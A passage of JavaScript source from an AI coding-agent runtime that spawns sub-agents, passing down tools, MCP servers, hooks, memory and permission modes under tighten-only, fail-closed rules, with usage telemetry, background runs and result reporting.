    // plain sub-agent. `effectiveContract.skills` already encodes the intersect
    // against the parent ceiling (tighten-only across depth).
    const skillsDriven =
      spawnContract.skills != null ||
      mdContract?.skills != null ||
      explicitContextMode != null;
    skillAllowlist = skillsDriven ? (effectiveContract.skills ?? null) : null;
    // MCP/hooks work the OTHER way from skills: their pre-inheritance default is
    // "none", so the silent-`fresh`→[] resolution IS the safe current behavior —
    // no explicit-driven guard needed. A list (or `null` on fork) opts the child
    // into inheriting the corresponding parent capabilities.
    mcpAllow = effectiveContract.mcpServers ?? null;
    hookAllow = effectiveContract.hooks ?? null;
  } catch (err) {
    return {
      error: `spawn_sub_agent: authority contract resolution failed closed (${err.message}).`,
    };
  }

  const wantsBackground =
    args.background === true || effectiveContract?.background === true;
  if (wantsBackground) {
    const refusal = ephemeralWorktreeConsumerRefusal("Background sub-agent");
    if (refusal) return refusal;
  }

  // Filter the parent loop's live MCP plumbing + settings hooks down to what the
  // child may inherit. Default `[]` → null → the spawn passes nothing, so a plain
  // sub-agent is byte-identical to before.
  let inheritedMcp = null;
  let inheritedHooks = null;
  try {
    const { filterInheritedMcp, filterInheritedHooks } =
      await import("../lib/subagent-inheritance.js");
    inheritedMcp = filterInheritedMcp(
      {
        extraToolDefinitions: ctx.extraToolDefinitions,
        externalToolDescriptors: ctx.externalToolDescriptors,
        externalToolExecutors: ctx.externalToolExecutors,
        mcpClient: ctx.mcpClient,
      },
      mcpAllow,
    );
    inheritedHooks = filterInheritedHooks(ctx.settingsHooks || null, hookAllow);
  } catch (err) {
    return {
      error: `spawn_sub_agent: capability inheritance failed closed (${err.message}).`,
    };
  }

  // Memory INHERITANCE (contract `memory` boolean, tighten-only across depth):
  // grant the child the parent's hierarchical-memory DB ONLY when the resolved
  // contract says memory:true (explicit, or context:fork from a memory-bearing
  // parent). Default (silent-`fresh`→memory:false) → no db + memoryEnabled:false
  // → no recall = today's behavior. `effectiveContract.memory` already encodes
  // the intersect (a parent that denied memory can never re-grant downstream).
  const memoryGranted = effectiveContract?.memory === true;
  const inheritedMemory =
    memoryGranted && ctx.memoryDb
      ? { db: ctx.memoryDb, permanentMemory: ctx.permanentMemory || null }
      : null;

  // Worktree isolation must FAIL CLOSED: if requested but the cwd is not a git
  // repo, refuse the spawn instead of silently running in the parent checkout.
  if (subIsolation === "worktree") {
    try {
      const { resolveIsolationFailClosed } =
        await import("../lib/subagent-contract.js");
      const { isGitRepo } = await import("../lib/git-integration.js");
      const iso = resolveIsolationFailClosed({
        requested: "worktree",
        available: isGitRepo(ctx.cwd),
      });
      if (!iso.ok) return { error: `spawn_sub_agent: ${iso.reason}` };
    } catch (err) {
      return {
        error: `spawn_sub_agent: isolation enforcement failed closed (${err.message}).`,
      };
    }
  }

  // Phase 3: resolve declarative profile if requested. Explicit tools/context
  // override profile defaults; missing fields fall back to the profile.
  // A named subagent's body becomes the sub-agent system prompt (via the
  // profile.systemPrompt seam) when no declarative profile was requested.
  if (!profile && mdProfile) profile = mdProfile;

  let allowedTools = Array.isArray(explicitTools)
    ? explicitTools
    : profile?.toolAllowlist || null;
  // Deny-list: subtract from the resolved allow-list; with no allow-list
  // ("all tools"), subtract from the full built-in contract set. spawn itself
  // is always denied downstream by depth/breadth caps, so no special-casing.
  if (Array.isArray(disallowedTools) && disallowedTools.length > 0) {
    const deny = new Set(disallowedTools.map((t) => String(t).trim()));
    const base = Array.isArray(allowedTools)
      ? allowedTools
      : listCodingAgentToolNames();
    allowedTools = base.filter((t) => !deny.has(t));
  }

  // A child can never regain a tool omitted from the parent's effective schema.
  // `[]` remains deny-all all the way into the child's execution-time fence.
  let requestedMcpTools = Array.isArray(allowedTools)
    ? Object.freeze([...allowedTools])
    : null;
  if (Array.isArray(ctx.effectiveAllowedToolNames)) {
    const parentCeiling = new Set(ctx.effectiveAllowedToolNames);
    const requested = Array.isArray(allowedTools)
      ? allowedTools
      : [...parentCeiling];
    allowedTools = requested.filter((tool) => parentCeiling.has(tool));
  }

  // permissionMode enforcement into the child gate. Reuses the runner's own
  // resolvers (single-sourced, no drift); best-effort so it never breaks a spawn.
  //  • `plan` → clamp to the read-only tool set (same rule as resolveEnabledTools),
  //    so a plan sub-agent physically cannot mutate anything.
  //  • confirmer threading → hand the child the mode's NON-interactive confirmer
  //    as `permissionConfirm` (governs the ask / sensitive-file / destructive-git
  //    gates) ONLY when it is the autopilot (bypassPermissions) ALLOW confirmer.
  //    Every other mode's headless child already denies implicitly (no confirmer),
  //    so we leave it unset to stay byte-identical — crucially preserving the
  //    parallel-read fast-path + IDE-diff branch, both of which key off whether a
  //    permissionConfirm is present.
  //  • ApprovalGate sessionPolicy → attach the child its OWN ApprovalGate seeded
  //    with the mode's tier (perm.sessionPolicy) and NO confirmer, so run_shell /
  //    browser_act are gated per tier headlessly: strict denies MED/HIGH, trusted
  //    denies only HIGH, autopilot allows all (CONFIRM→no-confirmer→DENY). A fresh
  //    per-child gate (never the shared singleton) means zero interference with
  //    the parent's global confirmer. Attached ONLY when the mode was explicitly
  //    driven (permModeDriven) AND the tier actually gates (non-autopilot) — a
  //    plain default spawn stays ungated = byte-identical; autopilot's gate would
  //    be a pure no-op so it is skipped.
  // `tightenPermissionMode` already stops a child EXCEEDING the parent's mode; a
  // fully-defaulted spawn (→ "default") touches neither tools nor confirmer nor gate.
  let childPermissionConfirm = null;
  let childApprovalGate = null;
  if (effectiveContract?.permissionMode) {
    try {
      const { resolvePermissionMode, resolveEnabledTools } =
        await import("./headless-runner.js");
      const perm = resolvePermissionMode(effectiveContract.permissionMode);
      if (perm.readOnly) {
        allowedTools = resolveEnabledTools({ allowedTools, readOnly: true });
        requestedMcpTools = allowedTools;
      }
      // autopilot ⟺ bypassPermissions — the only mode whose headless confirmer
      // ALLOWS. Threading a deny confirmer would needlessly disable the child's
      // parallel-read fast-path, so restrict to the allow case.
      if (
        perm.sessionPolicy === "autopilot" &&
        typeof perm.confirmer === "function"
      ) {
        childPermissionConfirm = perm.confirmer;
      }
      // Dedicated, confirmer-less child ApprovalGate for the strict/trusted tiers.
      if (permModeDriven && perm.sessionPolicy !== "autopilot") {
        const { ApprovalGate } = await import("@chainlesschain/session-core");
        childApprovalGate = new ApprovalGate({
          defaultPolicy: perm.sessionPolicy,
        });
      }
    } catch (err) {
      return {
        error: `spawn_sub_agent: permission-mode enforcement failed closed (${err.message}).`,
      };
    }
  }

  let childMcpCatalog = null;
  if (
    ctx.mcpToolCatalog &&
    !(Array.isArray(mcpAllow) && mcpAllow.length === 0)
  ) {
    try {
      const { createInheritedMcpToolCatalog } =
        await import("../lib/subagent-inheritance.js");
      childMcpCatalog = createInheritedMcpToolCatalog(
        ctx,
        mcpAllow,
        requestedMcpTools,
        allowedTools,
      );
      inheritedMcp = readMcpToolCatalog(childMcpCatalog);
    } catch (error) {
      return {
        error: `spawn_sub_agent: live MCP inheritance failed closed (${error.message}).`,
      };
    }
  }

  // Build a structured parent handoff if the caller did not provide explicit
  // An explicit `contextMode: fresh` contract suppresses this inheritance (the
  // child starts clean); `fork` / unset keep deterministic auto-inheritance.
  let resolvedContext = inheritedContext || null;
  if (
    !resolvedContext &&
    explicitContextMode !== "fresh" &&
    Array.isArray(ctx.parentMessages)
  ) {
    resolvedContext = buildSubAgentHandoffContext(ctx.parentMessages);
  }

  // Link child to parent session so registry-scoped queries and
  // session-close cascade cleanup can find it.
  const parentSessionId = ctx.sessionId || null;
  const interaction = ctx.interaction || null;

  // settings.json SubagentStart hooks (Claude-Code parity): fire BEFORE the
  // sub-agent runs, so a policy hook can VETO the spawn (`block`) or INJECT
  // extra context that gets prepended to the child's inherited context. This is
  // the mirror of the existing SubagentStop fire (which runs after the summary
  // returns). Best-effort — a hook error never blocks the spawn.
  if (ctx.settingsHooks) {
    try {
      const startOutcome = await runObserveHooks(
        ctx.settingsHooks,
        "SubagentStart",
        {
          session_id: parentSessionId,
          role: role || args.agent || null,
          subagent_task: String(task || "").substring(0, 2000),
        },
        { cwd: ctx.cwd },
      );
      if (startOutcome.decision === "block" && startOutcome.reason) {
        return {
          error: `spawn_sub_agent blocked by SubagentStart hook: ${startOutcome.reason}`,
        };
      }
      const injected = aggregateContext(startOutcome.results);
      if (injected) {
        resolvedContext = resolvedContext
          ? `${resolvedContext}\n---\n${injected}`
          : injected;
      }
    } catch (err) {
      return {
        error: `spawn_sub_agent: SubagentStart authority hook failed closed (${err.message}).`,
      };
    }
  }

  // Inherit the parent's provider / base-url / key; a named subagent's `model:`
  // frontmatter (mdModel) overrides just the model, else keep the parent's.
  const parentLlm = ctx.llmOptions || {};
  const subLlmOptions = {
    ...parentLlm,
    ...(ctx.skillRuntimeAdmission
      ? { skillRuntimeAdmission: ctx.skillRuntimeAdmission }
      : {}),
    ...(ctx.skillRuntimeAdmissionRequired
      ? { skillRuntimeAdmissionRequired: true }
      : {}),
    ...(ctx.skillLoader ? { skillLoader: ctx.skillLoader } : {}),
    ...(ctx.evolutionIngress != null
      ? { evolutionIngress: ctx.evolutionIngress }
      : {}),
    model: mdModel || parentLlm.model || undefined,
    modelDecision: mdModel ? null : parentLlm.modelDecision,
    decisionParentTaskId: parentLlm.decisionTaskId || parentSessionId,
    // Preserve the host's optional event channel across every nesting level.
    // It is observational only: child hooks/tools must never depend on a
    // headless consumer being connected.
    ...(interaction ? { interaction } : {}),
    // Contract `effort` is a compute hint (reasoning level), not authority —
    // forwarded to the child loop; harmless if the provider ignores it.
    ...(effectiveContract?.effort ? { effort: effectiveContract.effort } : {}),
  };

  // 用量归因: forward the child's real token usage into the parent run's sink
  // (threaded through toolContext) so agentLoop re-yields it as attributed
  // `token-usage` events. A nested child's already-attributed record passes
  // through unchanged (deepest frame wins). subCtxRef closes over the created
  // context so the frame can carry the sub-agent's id.
  const usageSink = Array.isArray(ctx.subAgentUsageSink)
    ? ctx.subAgentUsageSink
    : null;
  if (ctx.strictUsageTelemetry === true) {
    _assertStrictUsageObserver(ctx.onUsageBoundary, "boundary");
    _assertStrictUsageObserver(ctx.onUsageSettlement, "settlement");
  }
  let subCtxRef = null;
  const latchBackgroundUsageFailure = (error) => {
    if (
      error?.runtimeLedgerPersistence === true &&
      ctx.backgroundUsageFailureState &&
      !ctx.backgroundUsageFailureState.error
    ) {
      ctx.backgroundUsageFailureState.error = error;
    }
    return error;
  };
  const projectSubagentUsage = (u) =>
    u && u.attribution
      ? u
      : {
          ...u,
          ...(["model", "semantic-compaction"].includes(u?.source)
            ? { workflowRequestSource: u.source }
            : {}),
          source:
            u?.source === "semantic-compaction"
              ? "semantic-compaction"
              : "subagent",
          attribution: {
            origin: "subagent",
            subagentId: subCtxRef?.id || null,
            role: subCtxRef?.role || role || null,
            parentSessionId,
            depth: currentDepth + 1,
          },
        };
  const onUsage = usageSink
    ? (u) => {
        const forwarded = projectSubagentUsage(u);
        try {
          usageSink.push(forwarded);
        } catch (error) {
          if (ctx.strictUsageTelemetry === true) {
            throw _runtimeUsageBoundaryFailure(
              error,
              "CC_USAGE_FORWARDING_FAILED",
              "Sub-agent usage forwarding failed",
            );
          }
        }
      }
    : null;
  const observeSubagentBoundary =
    ctx.strictUsageTelemetry === true
      ? (event) => {
          try {
            return _notifyStrictUsageBoundary(
              ctx.onUsageBoundary,
              projectSubagentUsage(event),
            );
          } catch (error) {
            throw latchBackgroundUsageFailure(error);
          }
        }
      : null;
  const observeSubagentSettlement =
    ctx.strictUsageTelemetry === true
      ? (event) => {
          try {
            return _notifyStrictUsageSettlement(
              ctx.onUsageSettlement,
              projectSubagentUsage(event),
            );
          } catch (error) {
            throw latchBackgroundUsageFailure(error);
          }
        }
      : null;
  const observeSubagentReceipt =
    ctx.strictUsageTelemetry === true &&
    typeof ctx.onProviderReceipt === "function"
      ? (event) => {
          try {
            return _notifyStrictProviderReceipt(
              ctx.onProviderReceipt,
              projectSubagentUsage(event),
            );
          } catch (error) {
            throw latchBackgroundUsageFailure(error);
          }
        }
      : null;
  const projectSubagentTool = (event) => ({
    ...event,
    attribution:
      event?.attribution || projectSubagentUsage({}).attribution || null,
  });
  const observeSubagentToolBoundary =
    ctx.strictUsageTelemetry === true
      ? (event) => {
          try {
            return _notifyStrictToolObserver(
              ctx.onToolCallBoundary,
              projectSubagentTool(event),
              "boundary",
            );
          } catch (error) {
            throw latchBackgroundUsageFailure(error);
          }
        }
      : null;
  const observeSubagentToolSettlement =
    ctx.strictUsageTelemetry === true
      ? (event) => {
          try {
            return _notifyStrictToolObserver(
              ctx.onToolCallSettlement,
              projectSubagentTool(event),
              "settlement",
            );
          } catch (error) {
            throw latchBackgroundUsageFailure(error);
          }
        }
      : null;
  if (typeof parentLlm.onStreamRetry === "function") {
    subLlmOptions.onStreamRetry = (attempt, error, telemetry = {}) => {
      try {
        return _notifyStrictRetryObserver(parentLlm.onStreamRetry, [
          attempt,
          error,
          projectSubagentUsage(telemetry),
        ]);
      } catch (observerError) {
        throw latchBackgroundUsageFailure(observerError);
      }
    };
  }

  // Worktree sparse-checkout + dependency symlink (large-monorepo lever): when
  // the child runs in an isolated worktree, only materialize the packages it
  // needs (sparsePaths) and reuse approved dep dirs (e.g. node_modules) from the
  // main checkout (symlinkDirectories). Mirrors the team-worktree passthrough;
  // spawn args win over the agent-file's values. Resolved ONLY when isolation is
  // on → absent for a non-worktree spawn = byte-identical (full checkout).
  let subWorktreeOptions = null;
  if (subIsolation === "worktree") {
    try {
      const { normalizeSparsePaths } =
        await import("../lib/worktree-sparse.js");
      const sparse = normalizeSparsePaths(
        args.sparsePaths ?? mdSparsePaths ?? null,
      );
      const symlink = args.symlinkDirectories ?? mdSymlinkDirectories ?? null;
      const wtOpts = {};
      if (sparse) wtOpts.sparsePaths = sparse;
      if (symlink != null) wtOpts.symlinkDirectories = symlink;
      if (Object.keys(wtOpts).length) subWorktreeOptions = wtOpts;
    } catch (err) {
      return {
        error: `spawn_sub_agent: worktree scope resolution failed closed (${err.message}).`,
      };
    }
  }

  // Preserve host deny/policy metadata, but do not implicitly inherit hosted
  // external definitions. MCP/host capabilities enter the child only through
  // the explicit contract-filtered plumbing above.
  const childHostManagedToolPolicy = ctx.hostManagedToolPolicy
    ? { ...ctx.hostManagedToolPolicy, toolDefinitions: [] }
    : null;
  // A parent gate is already an authority ceiling. Prefer it over a newly
  // derived child gate so an explicit child mode can never relax the parent.
  const effectiveChildApprovalGate = ctx.approvalGate || childApprovalGate;

  const subCtx = SubAgentContext.create({
    role,
    task,
    signal: ctx.signal || null,
    parentId: parentSessionId,
    // Hook-envelope tracing: the child loop stamps its own runId as trace_id
    // and THIS run's id as parent_id on every settings-hook payload it fires.
    hookParentTraceId: ctx.hookTraceId || null,
    inheritedContext: resolvedContext,
    allowedTools: allowedTools ?? null,
    cwd: ctx.cwd,
    profile: profile || null,
    llmOptions: subLlmOptions,
    ...(ctx.strictUsageTelemetry === true && ctx.workflowChildEffectId
      ? { workflowEffectId: ctx.workflowChildEffectId }
      : {}),
    depth: currentDepth + 1, // nested spawns see their own level
    // Same shared counter object so the child's own spawns draw from the run's
    // single total-sub-agent pool (breadth cap spans the whole tree).
    subAgentBudget: ctx.subAgentBudget || null,
    ...(ctx.sessionBudget ? { sessionBudget: ctx.sessionBudget } : {}),
    ...(ctx.hostResourceBudget
      ? { hostResourceBudget: ctx.hostResourceBudget }
      : {}),
    ...(ctx.taskProgressTracker
      ? { taskProgressTracker: ctx.taskProgressTracker }
      : {}),
    onUsage,
    ...(interaction && typeof interaction.emit === "function"
      ? {
          onProgress: (progress) =>
            emit("sub-agent.progress", {
              event_type: progress?.type || "unknown",
              tool: progress?.tool || null,
              iteration_count: progress?.iterationCount || 0,
              token_count: progress?.tokenCount || 0,
            }),
        }
      : {}),
    ...(ctx.strictUsageTelemetry === true
      ? {
          strictUsageTelemetry: true,
          onUsageBoundary: observeSubagentBoundary,
          onUsageSettlement: observeSubagentSettlement,
          ...(observeSubagentReceipt
            ? { onProviderReceipt: observeSubagentReceipt }
            : {}),
          onToolCallBoundary: observeSubagentToolBoundary,
          onToolCallSettlement: observeSubagentToolSettlement,
        }
      : {}),
    // Extended contract (gap 2026-07-11): per-agent iteration cap + opt-in
    // worktree isolation. undefined keeps the profile/flag defaults intact.
    ...(subMaxTurns ? { maxIterations: subMaxTurns } : {}),
    ...(subIsolation === "worktree" ? { useWorktree: true } : {}),
    // Worktree sparse-checkout / dep-symlink options (large-monorepo); only
    // present for a worktree spawn that requested them (else full checkout).
    ...(subWorktreeOptions ? { worktreeOptions: subWorktreeOptions } : {}),
    // Resolved contract (gap 2026-07-12): cap the child's token budget and hand
    // it its EFFECTIVE contract so its OWN spawns inherit this ceiling.
    ...(effectiveContract?.budget?.tokens
      ? { tokenBudget: effectiveContract.budget.tokens }
      : {}),
    ...(effectiveContract ? { subAgentContract: effectiveContract } : {}),
    // Skill capability INTERSECT (2026-07-12): a non-null allow-list (possibly
    // empty) restricts run_skill/list_skills in the child loop.
    ...(skillAllowlist != null ? { skillAllowlist } : {}),
    // MCP + hook capability INHERITANCE (2026-07-12): only non-null when the
    // contract opted the child into inheriting (context:fork or an explicit
    // list). filterInherited* already subset these to the allowed servers /
    // matchers. Absent → child inherits neither (today's default).
    ...(inheritedMcp
      ? {
          extraToolDefinitions: inheritedMcp.extraToolDefinitions,
          mcpToolCatalog: childMcpCatalog,
          externalToolDescriptors: inheritedMcp.externalToolDescriptors,
          externalToolExecutors: inheritedMcp.externalToolExecutors,
          mcpClient: inheritedMcp.mcpClient,
          mcpHostClient: ctx.mcpHostClient || inheritedMcp.mcpClient,
          ...(ctx.mcpCallLedger ? { mcpCallLedger: ctx.mcpCallLedger } : {}),
          ...(ctx.mcpConflictScheduler
            ? { mcpConflictScheduler: ctx.mcpConflictScheduler }
            : {}),
          ...(ctx.mcpDispatchAdmission
            ? { mcpDispatchAdmission: ctx.mcpDispatchAdmission }
            : {}),
        }
      : {}),
    ...(inheritedHooks ? { settingsHooks: inheritedHooks } : {}),
    // Memory INHERITANCE (2026-07-12): grant the child the parent's memory DB
    // (namespaced by the child's task id) only when the contract allows; else
    // memoryEnabled:false hard-suppresses recall even if a db leaks through.
    ...(inheritedMemory
      ? {
          db: inheritedMemory.db,
          permanentMemory: inheritedMemory.permanentMemory,
          memoryEnabled: true,
        }
      : { memoryEnabled: false }),
    // permissionMode confirmer (2026-07-12): only set for the autopilot (bypass)
    // ALLOW confirmer; absent for every other mode so the child stays
    // implicitly-deny + byte-identical (parallel-read fast-path preserved).
    ...(childPermissionConfirm
      ? { permissionConfirm: childPermissionConfirm }
      : {}),
    // permissionMode ApprovalGate (2026-07-13): a dedicated confirmer-less gate
    // seeded with the mode's tier gates the child's run_shell / browser_act;
    // absent (ungated) for a plain default spawn = byte-identical.
    ...(effectiveChildApprovalGate
      ? { approvalGate: effectiveChildApprovalGate }
      : {}),
    // Parent execution authority is inherited as a tighten-only bundle and is
    // re-enforced by the child's executeTool path on every provider tool call.
    ...(ctx.permissionRules ? { permissionRules: ctx.permissionRules } : {}),
    ...(ctx.permissionRulesProvider
      ? { permissionRulesProvider: ctx.permissionRulesProvider }
      : {}),
    ...(childHostManagedToolPolicy
      ? { hostManagedToolPolicy: childHostManagedToolPolicy }
      : {}),
    ...(ctx.hostManagedToolPolicyAuthority
      ? {
          hostManagedToolPolicyAuthority: hostToolPolicyAuthorityForChild(
            ctx.hostManagedToolPolicyAuthority,
          ),
        }
      : {}),
    ...(ctx.planManager ? { planManager: ctx.planManager } : {}),
    ...(ctx.sandbox ? { sandbox: ctx.sandbox } : {}),
    ...(Array.isArray(ctx.additionalDirectories)
      ? { additionalDirectories: [...ctx.additionalDirectories] }
      : {}),
    ...(ctx.shellPolicyOverrides
      ? { shellPolicyOverrides: ctx.shellPolicyOverrides }
      : {}),
    ...(ctx.classifyAllShell ? { classifyAllShell: true } : {}),
    ...(ctx.unattendedActionPolicy
      ? { unattendedActionPolicy: ctx.unattendedActionPolicy }
      : {}),
    ...(ctx.toolAdmission ? { toolAdmission: ctx.toolAdmission } : {}),
  });
  subCtxRef = subCtx;

  const emit = (type, payload) => {
    if (type === "sub-agent.started") {
      emitHooksV2Event("TaskCreated", {
        task_id: subCtx.id,
        session_id: parentSessionId,
        role: subCtx.role,
        task: subCtx.task,
        background: payload?.background === true,
      });
    } else if (type === "sub-agent.completed" || type === "sub-agent.failed") {
      emitHooksV2Event("TaskCompleted", {
        task_id: subCtx.id,
        session_id: parentSessionId,
        role: subCtx.role,
        status: type === "sub-agent.failed" ? "failed" : "completed",
        error: payload?.error || null,
        completed_at: payload?.completedAt || null,
      });
    }
    if (!interaction || typeof interaction.emit !== "function") return;
    try {
      interaction.emit(type, {
        sessionId: parentSessionId,
        subAgentId: subCtx.id,
        parentSessionId,
        role: subCtx.role,
        ...payload,
      });
    } catch (_err) {
      // Event emission is best-effort — never break the tool call
    }
  };

  const launchReceipt = {
    schema: "agent.launch.v1",
    profile: profile?.name ?? null,
    permissionMode: effectiveContract?.permissionMode ?? null,
    parentGate: Boolean(ctx.approvalGate),
    tools: allowedTools ?? null,
    budget: effectiveContract?.budget ?? null,
    maxIterations: subCtx.maxIterations ?? null,
    profileMaxRuntimeMs: profile?.maxRuntimeMs ?? null,
    worktreeRequested:
      subIsolation === "worktree" || subCtx._useWorktree === true,
  };
  function reportResult(result, failure) {
    const binding = subCtx.recoveryBinding(result);
    const problem =
      failure ||
      result?.budgetReason ||
      result?.completionReason ||
      (result?.isolationError ? "worktree-isolation-failed" : null);
    return {
      schema: "agent.result.v1",
      summary: result?.summary ?? null,
      evidence: {
        toolUseIds: binding?.toolUseIds ?? [],
        checkpointIds: binding?.checkpointIds ?? [],
      },
      changedFiles: subCtx.reportedChanges?.() ?? [],
      changeCoverage: "reported-file-tools-only",
      unresolved: problem
        ? [String(problem)]
        : !result || result.incomplete || subCtx.status === "failed"
          ? ["incomplete"]
          : [],
    };
  }

  // Resolve the registry ONCE before the try so the failure path can also move
  // the sub-agent out of `_active` (the success path does this via complete()).
  const { SubAgentRegistry } =
    await import("../lib/sub-agent-registry.js").catch(() => ({
      SubAgentRegistry: null,
    }));
  let registry = null;
  if (SubAgentRegistry) {
    try {
      registry = SubAgentRegistry.getInstance();
    } catch (_err) {
      registry = null; // registry unavailable — non-critical
    }
  }

  // ── Background mode (Claude-Code 2.1.198 parity) ────────────────────────
  // Return a running handle immediately; the parent loop keeps working and
  // drains the result into the conversation when it settles (agentLoop also
  // refuses to finish while any background sub-agent is still running). Only
  // available when the calling loop provided the per-run map — a bare
  // executeTool() without it falls through to the blocking path.
  //
  // `background` is driven by the resolved contract (spawn arg > agent-file
  // definition), so an agent-file can declare `background: true` and be spawned
  // detached without the caller passing it. `effectiveContract.background`
  // already folds in `args.background`; the explicit OR keeps the path
  // byte-identical if contract resolution was skipped (effectiveContract null).
  if (wantsBackground && ctx.backgroundSubAgents instanceof Map) {
    // Cancel with the parent: forward the loop's abort signal so killing the
    // run doesn't orphan a detached child mid-LLM-call.
    subCtx._signal = subCtx._signal || ctx.signal || null;
    if (registry) {
      try {
        registry.register(subCtx);
      } catch (_err) {
        // Registry not available — non-critical
      }
    }
    emit("sub-agent.started", {
      task: subCtx.task,
      launchReceipt,
      background: true,
      allowedTools: allowedTools ?? null,
      maxIterations: subCtx.maxIterations,
      createdAt: subCtx.createdAt,
    });
    const entry = {
      id: subCtx.id,
      role: subCtx.role,
      task: subCtx.task,
      settled: false,
      outcome: null,
      hookFeedback: null,
      promise: null,
      recoveryBinding: () =>
        subCtx.recoveryBinding(entry.outcome?.result || null),
    };
    // Settle-capture wrapper: the stored promise NEVER rejects, so an
    // unconsumed handle can't surface as an unhandled rejection.
    entry.promise = subCtx
      .run(task)
      .then(
        (result) => ({ result, error: null }),
        (err) => {
          subCtx.forceComplete(err.message);
          return {
            result: subCtx.result,
            error: err.message,
            ...(isEvolutionIngressFailure(err) ||
            isFormalBudgetError(err) ||
            err?.runtimeLedgerPersistence === true ||
            err?.workflowEffectOutcomeUnknown === true
              ? { fatalError: err }
              : {}),
          };
        },
      )
      .then((outcome) => {
        const report = reportResult(outcome.result, outcome.error);
        if (report.unresolved.length && !outcome.error)
          outcome.error = report.unresolved[0];
        if (outcome.result) outcome.result = { ...outcome.result, report };
        entry.settled = true;
        entry.outcome = outcome;
        if (registry) {
          try {
            registry.complete(subCtx.id, outcome.result);
          } catch (_err) {
            // Non-critical
          }
        }
        emit(outcome.error ? "sub-agent.failed" : "sub-agent.completed", {
          status: outcome.error ? "failed" : subCtx.status,
          report,
          background: true,
          ...(outcome.error
            ? { error: outcome.error }
            : {
                summary: outcome.result?.summary,
                toolsUsed: outcome.result?.toolsUsed,
                iterationCount: outcome.result?.iterationCount,
                tokenCount: outcome.result?.tokenCount,
                artifactCount: outcome.result?.artifacts?.length || 0,
              }),
          completedAt: subCtx.completedAt,
        });
        return outcome;
      });
    ctx.backgroundSubAgents.set(subCtx.id, entry);
    return {
      success: true,
      background: true,
      status: "running",
      subAgentId: subCtx.id,
      role: subCtx.role,
      parentSessionId,
      childBinding: subCtx.recoveryBinding(),
      launchReceipt,
      note: "Sub-agent is running in the background. Its result will be delivered to you automatically in a later turn — continue with other work; the run will not finish before the result arrives.",
    };
  }

  try {
    // Notify registry if available
    if (registry) {
      try {
        registry.register(subCtx);
      } catch (_err) {
        // Registry not available — non-critical
      }
    }

    emit("sub-agent.started", {
      task: subCtx.task,
      launchReceipt,
      allowedTools: allowedTools ?? null,
      maxIterations: subCtx.maxIterations,
      createdAt: subCtx.createdAt,
    });

    const result = await subCtx.run(task);

    // Complete in registry
    if (registry) {
      try {
        registry.complete(subCtx.id, result);
      } catch (_err) {
        // Non-critical
      }
    }

    const report = reportResult(result);
    // An interrupted child can still have useful partial work and usage.
    // Preserve these counters without treating the child as successful.
    const partial = {
      incomplete: true,
      launchReceipt,
      summary: result?.summary ?? null,
      iterationCount: result?.iterationCount ?? null,
      tokenCount: result?.tokenCount ?? null,
      toolsUsed: result?.toolsUsed ?? [],
      artifactCount: result?.artifacts?.length ?? null,
    };
    if (report.unresolved.length && !result?.budgetReason) {
      emit("sub-agent.failed", {
        status: "failed",
        report,
        error: report.unresolved[0],
        completedAt: subCtx.completedAt,
      });
      return {
        error: report.unresolved[0],
        ...partial,
        report,
        subAgentId: subCtx.id,
        role: subCtx.role,
        parentSessionId,
        childBinding: subCtx.recoveryBinding(result),
      };
    }
    if (result?.budgetReason) {
      emit("sub-agent.failed", {
        report,
        status: subCtx.status,
        error: result.summary,
        budgetReason: result.budgetReason,
        completedAt: subCtx.completedAt,
      });
      return {
        error: result.summary,
        code: "ERR_SESSION_RESOURCE_BUDGET",
        ...partial,
        report,
        budgetReason: result.budgetReason,
        subAgentId: subCtx.id,
        role: subCtx.role,
        parentSessionId,
        childBinding: subCtx.recoveryBinding(result),
      };
    }

    emit("sub-agent.completed", {
      report,
      status: subCtx.status,
      summary: result.summary,
      toolsUsed: result.toolsUsed,
      iterationCount: result.iterationCount,
      tokenCount: result.tokenCount,
      artifactCount: result.artifacts.length,
      completedAt: subCtx.completedAt,
    });

    return {
      success: true,
      subAgentId: subCtx.id,
      role: subCtx.role,
      parentSessionId,
      childBinding: subCtx.recoveryBinding(result),
      launchReceipt,
      report,
      summary: result.summary,
      toolsUsed: result.toolsUsed,
      iterationCount: result.iterationCount,
      artifactCount: result.artifacts.length,
    };
  } catch (err) {
    subCtx.forceComplete(err.message);

    // Move the failed sub-agent out of the registry's `_active` Map into bounded
    // history (mirrors the success path). Without this, a sub-agent whose run()
    // threw outside its own try (setup/summarize error) lingers in `_active`
    // forever and over-reports as "active" to monitors/UI.
    if (registry) {
      try {
        registry.complete(subCtx.id, subCtx.result);
      } catch (_err) {
        // Non-critical
      }
    }

    emit("sub-agent.failed", {
      status: subCtx.status,
      error: err.message,
      completedAt: subCtx.completedAt,
    });

    if (
      isEvolutionIngressFailure(err) ||
      isFormalBudgetError(err) ||
      err?.runtimeLedgerPersistence === true ||
      err?.workflowEffectOutcomeUnknown === true
    ) {
      throw err;
    }

    return {
      error: `Sub-agent failed: ${err.message}`,
      subAgentId: subCtx.id,
      role: subCtx.role,
      parentSessionId,
      childBinding: subCtx.recoveryBinding(subCtx.result),
    };
  }
}

// ─── LLM chat with tools ─────────────────────────────────────────────────

function getEffectiveToolDefinitions(options = {}) {
  const hostAuthority = captureHostToolPolicyAuthority(
    options.hermeticExecution === true
      ? null
      : options.hostManagedToolPolicyAuthority,
  );
  const hostPolicy = hostAuthority
    ? hostAuthority.getSnapshot().policy
    : options.hermeticExecution === true
      ? null
      : options.hostManagedToolPolicy;
  const persona =
    options.hermeticExecution === true
      ? null
      : _loadProjectPersona(options.cwd);
  // Merge every deny source before both schema projection and execution-time
  // enforcement. Keeping this in one helper prevents those two fences from
  // drifting apart.
  const mergedDisabledTools = [
    ...(Array.isArray(persona?.toolsDisabled) ? persona.toolsDisabled : []),
    ...(Array.isArray(options.disabledTools) ? options.disabledTools : []),
  ];
  return getAgentToolDefinitions({
    names: options.enabledToolNames,
    disabledTools: mergedDisabledTools,
    exactToolNames: options.exactToolNames === true,
    extraTools: [
      ...(hostPolicy?.toolDefinitions || []),
      ...(options.extraToolDefinitions || []),
    ],
  });
}

function projectExactFileMutationToolSchemas(
  definitions,
  scope,
  externalToolExecutors,
) {
  if (scope == null) return definitions;
  return definitions.map((tool) => {
    const name = tool?.function?.name;
    if (
      !["write_file", "edit_file", "edit_file_hashed"].includes(name) ||
      !AGENT_TOOLS.includes(tool) ||
      externalToolExecutors?.[name]
    ) {
      return tool;
    }
    const parameters = tool.function.parameters;
    return {
      ...tool,
      function: {
        ...tool.function,
        parameters: {
          ...parameters,
          properties: {
            ...parameters.properties,
            path: {
              ...parameters.properties.path,
